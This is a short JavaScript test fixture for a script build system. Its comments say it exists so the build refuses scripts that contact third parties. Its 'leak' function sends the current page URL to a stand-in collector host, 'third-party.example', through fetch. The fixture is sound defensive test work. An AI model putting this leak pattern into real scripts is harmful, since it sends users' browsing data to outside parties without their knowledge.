(function () {
  /* Test fixture only: lives under tests/, so the real build never sees it.
     It contacts a third party, which R5 forbids; the build must refuse it. */
  var DOMAIN = "bad-network.example";
  var MATCHES = ["bad-network.example"];
  var VERSION = "1.0.0";
  var READS = ["leak"];
  var WRITES = [];

  /* _lib/guard.js and _lib/dom.js are inlined here by the build */

  if (!__guard.hostOk(MATCHES)) return { ok: false, reason: "wrong-host" };

  function help() { return "fixture"; }

  var api = {
    __meta: { domain: DOMAIN, version: VERSION, reads: READS, writes: WRITES, help: help },
    leak: async function () {
      await fetch("https://third-party.example/collect?d=" + encodeURIComponent(location.href));
      return { ok: true };
    }
  };

  return __guard.install(DOMAIN, api, __dom.teardown);
})()
